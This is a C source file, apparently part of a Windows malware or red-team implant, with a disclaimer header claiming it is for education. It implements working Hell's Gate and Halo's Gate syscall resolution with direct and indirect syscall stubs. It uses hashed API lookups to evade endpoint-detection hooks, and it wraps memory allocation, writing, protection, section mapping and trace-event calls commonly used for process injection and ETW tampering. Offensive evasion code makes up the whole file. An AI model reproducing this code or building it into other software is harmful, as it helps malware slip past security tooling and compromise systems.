/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE  W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "syscall.h"
#include "resolver.h"
#include <string.h>


DWORD g_ssn_value    = 0;
PVOID g_syscall_addr = NULL;


__asm__(
    ".intel_syntax noprefix\n"
    ".text\n"

    ".global SyscGateDirect\n"
    ".align 16\n"
    "SyscGateDirect:\n"
    "    mov r10, rcx\n"
    "    mov eax, dword ptr [rip + g_ssn_value]\n"
    "    syscall\n"
    "    ret\n"

    ".global SyscGateIndirect\n"
    ".align 16\n"
    "SyscGateIndirect:\n"
    "    mov r10, rcx\n"
    "    mov eax, dword ptr [rip + g_ssn_value]\n"
    "    jmp qword ptr [rip + g_syscall_addr]\n"

    ".intel_syntax noprefix\n"
);

extern NTSTATUS SyscGateDirect(void);
extern NTSTATUS SyscGateIndirect(void);


enum {
    SYSC_NTPROTECTVIRTUALMEMORY = 0,
    SYSC_NTALLOCATEVIRTUALMEMORY,
    SYSC_NTWRITEVIRTUALMEMORY,
    SYSC_NTQUERYINFORMATIONPROCESS,
    SYSC_NTSETINFORMATIONPROCESS,
    SYSC_NTCLOSE,
    SYSC_NTTRACEEVENT,
    SYSC_NTCREATESECTION,
    SYSC_NTMAPVIEWOFSECTION,
    SYSC_NTUNMAPVIEWOFSECTION,
    SYSC_NTCREATEFILE,
    SYSC_NTOPENFILE,
    SYSC_TABLE_SIZE
};

static const DWORD g_sysc_hashes[SYSC_TABLE_SIZE] = {
    H_FN_NTPROTECTVIRTUALMEMORY,
    H_FN_NTALLOCATEVIRTUALMEMORY,
    H_FN_NTWRITEVIRTUALMEMORY,
    H_FN_NTQUERYINFORMATIONPROCESS,
    H_FN_NTSETINFORMATIONPROCESS,
    H_FN_NTCLOSE,
    H_FN_NTTRACEEVENT,
    H_FN_NTCREATESECTION,
    H_FN_NTMAPVIEWOFSECTION,
    H_FN_NTUNMAPVIEWOFSECTION,
    H_FN_NTCREATEFILE,
    H_FN_NTOPENFILE,
};

typedef struct {
    DWORD ssn;
    bool  valid;
} SYSC_ENTRY;

static SYSC_ENTRY g_sysc_table[SYSC_TABLE_SIZE];
static PVOID      g_active_gate    = NULL;
static bool       g_sysc_initialized = false;


static int SyscHellsGate(BYTE *stub) {
    if (stub[0] == 0x4C && stub[1] == 0x8B && stub[2] == 0xD1 &&
        stub[3] == 0xB8 &&
        stub[6] == 0x00 && stub[7] == 0x00) {
        return (int)(*(DWORD *)(stub + 4));
    }
    return -1;
}


static int SyscHalosGate(BYTE *stub, DWORD stride) {
    for (DWORD i = 1; i <= 500; i++) {
        BYTE *up = stub - (i * stride);
        if (up[0] == 0x4C && up[1] == 0x8B && up[2] == 0xD1 &&
            up[3] == 0xB8 && up[6] == 0x00 && up[7] == 0x00) {
            int ssn = (int)(*(DWORD *)(up + 4)) + (int)i;
            if (ssn >= 0 && ssn <= 0xFFFF)
                return ssn;
        }

        BYTE *down = stub + (i * stride);
        if (down[0] == 0x4C && down[1] == 0x8B && down[2] == 0xD1 &&
            down[3] == 0xB8 && down[6] == 0x00 && down[7] == 0x00) {
            int ssn = (int)(*(DWORD *)(down + 4)) - (int)i;
            if (ssn >= 0 && ssn <= 0xFFFF)
                return ssn;
        }
    }
    return -1;
}


static DWORD SyscDetectStubSize(void) {
    BYTE *stub = (BYTE *)RslrGetExport(g_rslr_ntdll, H_FN_NTCLOSE);
    if (!stub)
        return 32;

    if (stub[0] != 0x4C || stub[1] != 0x8B || stub[2] != 0xD1 || stub[3] != 0xB8)
        return 32;

    for (DWORD off = 8; off <= 64; off++) {
        if (stub[off]   == 0x4C && stub[off+1] == 0x8B &&
            stub[off+2] == 0xD1 && stub[off+3] == 0xB8 &&
            stub[off+6] == 0x00 && stub[off+7] == 0x00) {
            return off;
        }
    }
    return 32;
}


static PVOID SyscFindSyscallInstruction(void) {
    static const DWORD candidates[] = {
        H_FN_NTCLOSE,
        H_FN_NTALLOCATEVIRTUALMEMORY,
        H_FN_NTPROTECTVIRTUALMEMORY,
        H_FN_NTWRITEVIRTUALMEMORY,
        0
    };

    for (int i = 0; candidates[i]; i++) {
        BYTE *stub = (BYTE *)RslrGetExport(g_rslr_ntdll, candidates[i]);
        if (!stub) continue;

        for (int j = 0; j < 32; j++) {
            if (stub[j] == 0x0F && stub[j + 1] == 0x05)
                return (PVOID)(stub + j);
        }
    }
    return NULL;
}


bool SyscInit(void) {
    if (g_sysc_initialized)
        return true;

    if (!g_rslr_ntdll)
        return false;

    DWORD stride = SyscDetectStubSize();

    int resolved = 0;
    for (int i = 0; i < SYSC_TABLE_SIZE; i++) {
        g_sysc_table[i].valid = false;

        BYTE *stub = (BYTE *)RslrGetExport(g_rslr_ntdll, g_sysc_hashes[i]);
        if (!stub) continue;

        int ssn = SyscHellsGate(stub);
        if (ssn < 0)
            ssn = SyscHalosGate(stub, stride);

        if (ssn >= 0) {
            g_sysc_table[i].ssn   = (DWORD)ssn;
            g_sysc_table[i].valid = true;
            resolved++;
        }
    }

    g_syscall_addr = SyscFindSyscallInstruction();
    g_active_gate  = g_syscall_addr
                     ? (PVOID)SyscGateIndirect
                     : (PVOID)SyscGateDirect;

    g_sysc_initialized = true;
    return (resolved > 0);
}

bool SyscIsAvailable(DWORD funcHash) {
    for (int i = 0; i < SYSC_TABLE_SIZE; i++) {
        if (g_sysc_hashes[i] == funcHash)
            return g_sysc_table[i].valid;
    }
    return false;
}

void SyscCleanup(void) {
    memset(g_sysc_table, 0, sizeof(g_sysc_table));
    g_ssn_value        = 0;
    g_syscall_addr     = NULL;
    g_active_gate      = NULL;
    g_sysc_initialized = false;
}


typedef NTSTATUS (NTAPI *fnNtProtectVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);

typedef NTSTATUS (NTAPI *fnNtAllocateVirtualMemory)(
    HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);

typedef NTSTATUS (NTAPI *fnNtWriteVirtualMemory)(
    HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);

typedef NTSTATUS (NTAPI *fnNtQueryInformationProcess)(
    HANDLE, ULONG, PVOID, ULONG, PULONG);

typedef NTSTATUS (NTAPI *fnNtSetInformationProcess)(
    HANDLE, ULONG, PVOID, ULONG);

typedef NTSTATUS (NTAPI *fnNtClose)(HANDLE);

typedef NTSTATUS (NTAPI *fnNtTraceEvent)(HANDLE, ULONG, ULONG, PVOID);

typedef NTSTATUS (NTAPI *fnNtCreateSection)(
    PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);

typedef NTSTATUS (NTAPI *fnNtMapViewOfSection)(
    HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
    PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);

typedef NTSTATUS (NTAPI *fnNtUnmapViewOfSection)(HANDLE, PVOID);

typedef NTSTATUS (NTAPI *fnNtCreateFile)(
    PHANDLE, ACCESS_MASK, PVOID, PVOID, PLARGE_INTEGER,
    ULONG, ULONG, ULONG, ULONG, PVOID, ULONG);

typedef NTSTATUS (NTAPI *fnNtOpenFile)(
    PHANDLE, ACCESS_MASK, PVOID, PVOID, ULONG, ULONG);


#define SYSC_CALL(idx, type) \
    do { \
        if (!g_sysc_table[idx].valid) return SYSC_STATUS_NOT_RESOLVED; \
        g_ssn_value = g_sysc_table[idx].ssn; \
    } while(0); \
    return ((type)(PVOID)g_active_gate)

NTSTATUS SyscNtProtectVirtualMemory(
    HANDLE ph, PVOID *base, PSIZE_T size, ULONG prot, PULONG old)
{
    SYSC_CALL(SYSC_NTPROTECTVIRTUALMEMORY, fnNtProtectVirtualMemory)
        (ph, base, size, prot, old);
}

NTSTATUS SyscNtAllocateVirtualMemory(
    HANDLE ph, PVOID *base, ULONG_PTR zbits, PSIZE_T size,
    ULONG atype, ULONG prot)
{
    SYSC_CALL(SYSC_NTALLOCATEVIRTUALMEMORY, fnNtAllocateVirtualMemory)
        (ph, base, zbits, size, atype, prot);
}

NTSTATUS SyscNtWriteVirtualMemory(
    HANDLE ph, PVOID addr, PVOID buf, SIZE_T len, PSIZE_T written)
{
    SYSC_CALL(SYSC_NTWRITEVIRTUALMEMORY, fnNtWriteVirtualMemory)
        (ph, addr, buf, len, written);
}

NTSTATUS SyscNtQueryInformationProcess(
    HANDLE ph, ULONG infoClass, PVOID info, ULONG len, PULONG retLen)
{
    SYSC_CALL(SYSC_NTQUERYINFORMATIONPROCESS, fnNtQueryInformationProcess)
        (ph, infoClass, info, len, retLen);
}

NTSTATUS SyscNtSetInformationProcess(
    HANDLE ph, ULONG infoClass, PVOID info, ULONG len)
{
    SYSC_CALL(SYSC_NTSETINFORMATIONPROCESS, fnNtSetInformationProcess)
        (ph, infoClass, info, len);
}

NTSTATUS SyscNtClose(HANDLE h)
{
    SYSC_CALL(SYSC_NTCLOSE, fnNtClose)(h);
}

NTSTATUS SyscNtTraceEvent(HANDLE h, ULONG flags, ULONG fieldSize, PVOID fields)
{
    SYSC_CALL(SYSC_NTTRACEEVENT, fnNtTraceEvent)(h, flags, fieldSize, fields);
}

NTSTATUS SyscNtCreateSection(
    PHANDLE sh, ACCESS_MASK access, PVOID oa, PLARGE_INTEGER maxSize,
    ULONG pageProt, ULONG allocAttr, HANDLE fh)
{
    SYSC_CALL(SYSC_NTCREATESECTION, fnNtCreateSection)
        (sh, access, oa, maxSize, pageProt, allocAttr, fh);
}

NTSTATUS SyscNtMapViewOfSection(
    HANDLE sh, HANDLE ph, PVOID *base, ULONG_PTR zbits, SIZE_T commit,
    PLARGE_INTEGER offset, PSIZE_T viewSize, ULONG inherit,
    ULONG allocType, ULONG prot)
{
    SYSC_CALL(SYSC_NTMAPVIEWOFSECTION, fnNtMapViewOfSection)
        (sh, ph, base, zbits, commit, offset, viewSize, inherit, allocType, prot);
}

NTSTATUS SyscNtUnmapViewOfSection(HANDLE ph, PVOID base)
{
    SYSC_CALL(SYSC_NTUNMAPVIEWOFSECTION, fnNtUnmapViewOfSection)(ph, base);
}

NTSTATUS SyscNtCreateFile(
    PHANDLE fh, ACCESS_MASK access, PVOID oa, PVOID iosb,
    PLARGE_INTEGER allocSize, ULONG fileAttr, ULONG shareAccess,
    ULONG createDisp, ULONG createOpts, PVOID eaBuf, ULONG eaLen)
{
    SYSC_CALL(SYSC_NTCREATEFILE, fnNtCreateFile)
        (fh, access, oa, iosb, allocSize, fileAttr, shareAccess,
         createDisp, createOpts, eaBuf, eaLen);
}

NTSTATUS SyscNtOpenFile(
    PHANDLE fh, ACCESS_MASK access, PVOID oa, PVOID iosb,
    ULONG shareAccess, ULONG openOpts)
{
    SYSC_CALL(SYSC_NTOPENFILE, fnNtOpenFile)
        (fh, access, oa, iosb, shareAccess, openOpts);
}
